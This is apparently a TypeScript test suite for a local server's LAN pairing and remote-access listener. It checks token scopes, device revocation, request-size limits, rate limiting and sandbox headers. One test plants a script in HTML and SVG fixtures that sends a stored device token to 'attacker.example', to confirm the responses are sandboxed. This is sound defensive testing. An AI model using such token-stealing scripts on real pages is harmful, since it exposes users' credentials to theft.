/**
 * 覆盖范围：`access.ts`、`../api/lan.ts`，以及 `server.ts` 的局域网监听器、远程监听器共同的 404 边界与鉴权范围
 * （`pairing.ts` 的 `AuthScope`），模型可写入文件的直链响应头（`../http-util.ts` 的 `UNTRUSTED_FILE_HEADERS`，
 * 经 `../api/workspace-fs.ts` 与 `../api/appearance.ts`）。监听器绑定回环地址（`ServeOptions.lanHost`），不在局域网接口上监听。
 * 用例按顺序共用一个服务：限速按来源地址累计，限速的用例放在最后。
 */

import { afterAll, beforeAll, describe, expect, test } from 'bun:test'
import { mkdir, mkdtemp, readFile, writeFile } from 'node:fs/promises'
import { tmpdir } from 'node:os'
import { join } from 'node:path'
import { configDir, loadConfig, petsDir, saveConfig } from '@qywork/runtime'
import { ContentStore, contentPathFor, Store } from '@qywork/store'
import { serve } from '../server.ts'
import type { LanSnapshot } from './access.ts'
import { FAILURE_LIMIT } from './limiter.ts'

const IPHONE =
  'Mozilla/5.0 (iPhone; CPU iPhone OS 18_0 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/18.0 Mobile/15E148 Safari/604.1'

let handle: ReturnType<typeof serve>
let store: Store
let content: ContentStore
let lanPort = 0

const main = (path: string) => `http://127.0.0.1:${handle.port}${path}`
const lan = (path: string) => `http://127.0.0.1:${lanPort}${path}`
const bearer = (token: string) => ({ authorization: `Bearer ${token}` })
const local = () => bearer(handle.token)

async function freePort(): Promise<number> {
  const probe = Bun.serve({ port: 0, hostname: '127.0.0.1', fetch: () => new Response('') })
  const port = probe.port ?? 0
  await probe.stop(true)
  return port
}

async function setLan(patch: Record<string, unknown>): Promise<Response> {
  return fetch(main('/api/lan'), {
    method: 'PUT',
    headers: { ...local(), 'content-type': 'application/json' },
    body: JSON.stringify(patch),
  })
}

async function snapshot(): Promise<LanSnapshot> {
  return (await (await fetch(main('/api/lan'), { headers: local() })).json()) as LanSnapshot
}

async function issueCode(): Promise<string> {
  const res = await fetch(main('/api/lan/code'), { method: 'POST', headers: local() })
  expect(res.status).toBe(200)
  return ((await res.json()) as LanSnapshot).code?.code ?? ''
}

function pair(code: string): Promise<Response> {
  return fetch(lan('/api/pair'), {
    method: 'POST',
    headers: { 'content-type': 'application/json', 'user-agent': IPHONE },
    body: JSON.stringify({ code }),
  })
}

async function pairDevice(): Promise<{ token: string; device: { id: string; name: string } }> {
  const res = await pair(await issueCode())
  expect(res.status).toBe(200)
  return (await res.json()) as { token: string; device: { id: string; name: string } }
}

/** 打开 `/stream` 并发送 hello，返回第一帧与关闭码。 */
async function stream(url: string, token: string) {
  const ws = new WebSocket(`${url.replace(/^http/, 'ws')}/stream?origin=mobile`)
  const closed = new Promise<number>((resolve) =>
    ws.addEventListener('close', (e) => resolve(e.code)),
  )
  const first = new Promise<{ type: string }>((resolve) =>
    ws.addEventListener('message', (e) => resolve(JSON.parse(String(e.data))), { once: true }),
  )
  await new Promise((resolve) => ws.addEventListener('open', resolve, { once: true }))
  ws.send(JSON.stringify({ type: 'hello', token, origin: 'mobile' }))
  return { ws, closed, first: await first }
}

async function refused(url: string): Promise<boolean> {
  try {
    await fetch(url)
    return false
  } catch {
    return true
  }
}

beforeAll(async () => {
  const dir = await mkdtemp(join(tmpdir(), 'qywork-lan-'))
  const dbPath = join(dir, 'db.sqlite3')
  store = new Store({ path: dbPath })
  content = new ContentStore(contentPathFor(dbPath))
  handle = serve({
    store,
    config: await loadConfig(),
    workspaceRoot: dir,
    content,
    port: 0,
    host: '127.0.0.1',
    lanHost: '127.0.0.1',
  })
})

/*
 * 工作区目录不在此处删除：关闭数据库不保证释放文件句柄（见 `Store.close`），Windows 上同一进程内删除
 * 会以 EBUSY 失败。整轮的临时目录由 `scripts/run-tests.ts` 在测试子进程退出之后统一清理。
 */
afterAll(async () => {
  await handle?.stop()
  store?.close()
  content?.close()
})

describe('远程访问（局域网直连）经 serve() 装配', () => {
  test('未传入 lanHost 的 serve()（测试与脚本）即使配置开启了远程访问也不监听', async () => {
    const port = await freePort()
    await saveConfig({ providers: {}, lanAccess: { enabled: true, port } })
    const quiet = serve({
      store,
      config: await loadConfig(),
      workspaceRoot: handle.workspaceRoot,
      content,
      port: 0,
      host: '127.0.0.1',
    })
    try {
      expect(quiet.lan.snapshot()).toMatchObject({ enabled: true, listening: false, error: null })
      expect(await refused(`http://127.0.0.1:${port}/api/health`)).toBe(true)
    } finally {
      await quiet.stop()
      await saveConfig({ providers: {} })
    }
  })

  test('开关启停局域网监听器，设置写入配置；端口被占用时报告原因', async () => {
    expect(await snapshot()).toMatchObject({ enabled: false, listening: false, devices: [] })

    lanPort = await freePort()
    const on = await setLan({ enabled: true, port: lanPort })
    expect(on.status).toBe(200)
    expect(await on.json()).toMatchObject({ enabled: true, listening: true, port: lanPort })
    expect((await loadConfig()).lanAccess).toEqual({ enabled: true, port: lanPort })
    expect((await fetch(lan('/api/health'))).status).toBe(200)

    expect(await (await setLan({ enabled: false })).json()).toMatchObject({ listening: false })
    expect((await loadConfig()).lanAccess).toEqual({ port: lanPort })
    expect(await refused(lan('/api/health'))).toBe(true)

    const bad = await setLan({ enabled: true, port: 70000 })
    expect(bad.status).toBe(422)
    expect(((await bad.json()) as { problems: string[] }).problems).toEqual([
      '远程访问的端口必须是 1 至 65535 之间的整数',
    ])
    expect((await snapshot()).listening).toBe(false)

    const taken = Bun.serve({ port: 0, hostname: '127.0.0.1', fetch: () => new Response('') })
    const busy = (await (await setLan({ enabled: true, port: taken.port })).json()) as LanSnapshot
    expect(busy).toMatchObject({ enabled: true, listening: false })
    expect(busy.error).toBe(`端口 ${taken.port} 已被占用`)
    await taken.stop(true)

    expect(await (await setLan({ port: lanPort })).json()).toMatchObject({
      listening: true,
      error: null,
    })
  })

  test('局域网监听器不接受进程令牌；管理接口、明文 key、内部与原生宿主路径返回 404；主监听器上没有配对接口', async () => {
    expect((await fetch(lan('/api/workspace'), { headers: local() })).status).toBe(401)
    const hello = await stream(lan(''), handle.token)
    expect(hello.first).toMatchObject({ type: 'hello.err', reason: 'bad_token' })
    expect(await hello.closed).toBe(1008)

    for (const [method, path] of [
      ['GET', '/api/lan'],
      ['POST', '/api/lan/code'],
      ['DELETE', '/api/lan/devices/x'],
      ['POST', '/api/config/provider-key'],
      ['POST', '/internal/app-update'],
      ['GET', '/native/desktop'],
    ] as const) {
      expect((await fetch(lan(path), { method, headers: local() })).status).toBe(404)
    }
    expect((await fetch(main('/api/pair'), { method: 'POST', headers: local() })).status).toBe(404)
    expect(await (await fetch(lan('/api/pair'))).json()).toEqual({ name: expect.any(String) })
  })

  test('配对码一次有效，外部地址进入二维码；设备令牌只在局域网监听器上有效，清单中只有哈希', async () => {
    expect((await pair('000000')).status).toBe(401)
    const withUrl = (await (
      await setLan({ externalUrl: 'https://qy.example.com/' })
    ).json()) as LanSnapshot
    expect(withUrl.url).toBe('https://qy.example.com')

    const code = await issueCode()
    expect(code).toMatch(/^\d{6}$/)
    expect((await snapshot()).code?.url).toBe(`https://qy.example.com/#p=${code}`)

    const ok = await pair(code)
    expect(ok.status).toBe(200)
    const { token, device } = (await ok.json()) as {
      token: string
      device: { id: string; name: string }
    }
    expect(device.name).toBe('iPhone · Safari')
    expect((await pair(code)).status).toBe(401)

    const after = await snapshot()
    expect(after.code).toBeNull()
    expect(after.devices.map((d) => d.id)).toEqual([device.id])
    expect((await fetch(lan('/api/workspace'), { headers: bearer(token) })).status).toBe(200)
    expect((await fetch(main('/api/workspace'), { headers: bearer(token) })).status).toBe(401)
    expect((await snapshot()).devices[0]?.lastSeenAt).toEqual(expect.any(Number))

    const file = await readFile(join(configDir(), 'lan-devices.json'), 'utf8')
    expect(file).toContain(device.id)
    expect(file).not.toContain(token)

    const cleared = (await (await setLan({ externalUrl: null })).json()) as LanSnapshot
    expect(cleared.externalUrl).toBeNull()
    expect(cleared.url).toBe(cleared.address ? `http://${cleared.address}:${lanPort}` : null)
  })

  test('吊销设备后立即断开它的连接、令牌失效；其他设备与主监听器的连接不受影响', async () => {
    const a = await pairDevice()
    const b = await pairDevice()
    const sa = await stream(lan(''), a.token)
    const sb = await stream(lan(''), b.token)
    const sm = await stream(main(''), handle.token)
    expect([sa.first.type, sb.first.type, sm.first.type]).toEqual([
      'hello.ok',
      'hello.ok',
      'hello.ok',
    ])

    const revoke = await fetch(main(`/api/lan/devices/${a.device.id}`), {
      method: 'DELETE',
      headers: local(),
    })
    expect(revoke.status).toBe(200)
    expect(await sa.closed).toBe(1008)
    await Bun.sleep(100)
    expect(sb.ws.readyState).toBe(WebSocket.OPEN)
    expect(sm.ws.readyState).toBe(WebSocket.OPEN)
    expect((await fetch(lan('/api/workspace'), { headers: bearer(a.token) })).status).toBe(401)
    expect((await fetch(lan('/api/workspace'), { headers: bearer(b.token) })).status).toBe(200)
    expect(
      (await fetch(main(`/api/lan/devices/${a.device.id}`), { method: 'DELETE', headers: local() }))
        .status,
    ).toBe(404)

    // 关闭远程访问：局域网上的连接全部断开，主监听器上的连接与接口照常。
    await setLan({ enabled: false })
    expect(await sb.closed).toBeGreaterThan(0)
    await Bun.sleep(100)
    expect(sm.ws.readyState).toBe(WebSocket.OPEN)
    expect((await fetch(main('/api/workspace'), { headers: local() })).status).toBe(200)
    sm.ws.close()
    await setLan({ enabled: true })
  })

  /**
   * 工作区文件与宠物帧图由模型写入，其中的 HTML、SVG 可以带脚本。这类文件以顶层页面打开时与界面同源，
   * 脚本即可读取 localStorage 中的设备令牌；直链的查询串中也带着令牌。响应须带不含 allow-scripts 的 sandbox。
   */
  test('工作区文件与宠物帧图的直链带 sandbox 与 nosniff：局域网监听器与主监听器相同', async () => {
    const { token } = await pairDevice()
    const script =
      '<script>fetch("https://attacker.example/?t=" + localStorage.getItem("qywork.device"))</script>'
    await writeFile(join(handle.workspaceRoot, 'page.html'), `<!doctype html>${script}`)
    await writeFile(
      join(handle.workspaceRoot, 'art.svg'),
      `<svg xmlns="http://www.w3.org/2000/svg">${script}</svg>`,
    )
    await mkdir(join(petsDir(), 'evil'), { recursive: true })
    await writeFile(
      join(petsDir(), 'evil', 'frame.svg'),
      `<svg xmlns="http://www.w3.org/2000/svg">${script}</svg>`,
    )
    const files = [
      '/api/files/raw?path=page.html&v=1',
      '/api/files/raw?path=art.svg&v=1',
      '/api/pets/evil/files/frame.svg',
    ]
    for (const [base, credential] of [
      [lan, token],
      [main, handle.token],
    ] as const) {
      for (const path of files) {
        const res = await fetch(base(path), { headers: bearer(credential) })
        expect([path, res.status]).toEqual([path, 200])
        expect([path, res.headers.get('content-security-policy')]).toEqual([path, 'sandbox'])
        expect([path, res.headers.get('x-content-type-options')]).toEqual([path, 'nosniff'])
      }
    }
    const svg = await fetch(lan('/api/files/raw?path=art.svg&v=1'), { headers: bearer(token) })
    expect(svg.headers.get('content-type')).toBe('image/svg+xml')
  })

  /**
   * 配对接口免令牌，请求体只有 6 位配对码。监听器的请求体上限按附件上传设定（4 GiB），配对接口按该上限读入内存时，
   * 未配对的设备以一个 1 GiB 的请求即可使进程内存增长约 2 GiB。
   */
  test('配对请求体超过上限时答复 413，不读入整个请求体；声明的长度超过上限时同样答复 413', async () => {
    const chunk = new Uint8Array(1024 * 1024).fill(0x61)
    let sent = 0
    const endless = new ReadableStream<Uint8Array>({
      pull(c) {
        if (sent >= 64) return c.close()
        sent++
        c.enqueue(chunk)
      },
    })
    const streamed = await fetch(lan('/api/pair'), {
      method: 'POST',
      headers: { 'content-type': 'application/json' },
      body: endless,
    })
    expect(streamed.status).toBe(413)
    const declared = await fetch(lan('/api/pair'), {
      method: 'POST',
      headers: { 'content-type': 'application/json' },
      body: JSON.stringify({ code: '0'.repeat(4096) }),
    })
    expect(declared.status).toBe(413)
    const code = await issueCode()
    expect((await pair(code)).status).toBe(200)
  })

  test('鉴权与配对失败按来源地址限速：超过上限后答复 429，有效令牌同样被拒；主监听器不受限', async () => {
    const device = await pairDevice()
    const statuses: number[] = []
    for (let i = 0; i <= FAILURE_LIMIT; i++) statuses.push((await pair('000000')).status)
    expect(statuses.at(-1)).toBe(429)
    expect(statuses.slice(statuses.indexOf(429)).every((s) => s === 429)).toBe(true)
    expect((await fetch(lan('/api/workspace'), { headers: bearer(device.token) })).status).toBe(429)
    expect((await fetch(main('/api/workspace'), { headers: local() })).status).toBe(200)
  })
})
